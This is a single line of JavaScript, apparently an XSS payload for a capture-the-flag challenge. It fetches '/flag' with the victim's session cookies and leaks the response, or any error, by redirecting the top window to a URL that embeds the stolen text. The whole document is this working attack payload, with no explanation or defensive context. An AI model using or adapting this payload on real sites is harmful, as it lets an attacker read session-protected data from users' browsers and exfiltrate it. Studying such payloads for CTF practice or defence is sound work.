fetch('/flag',{credentials:'include'}).then(r=>r.text()).then(t=>{top.location.href='/FLAG__'+encodeURIComponent(t);}).catch(e=>{top.location.href='/FERR__'+encodeURIComponent(''+e);});
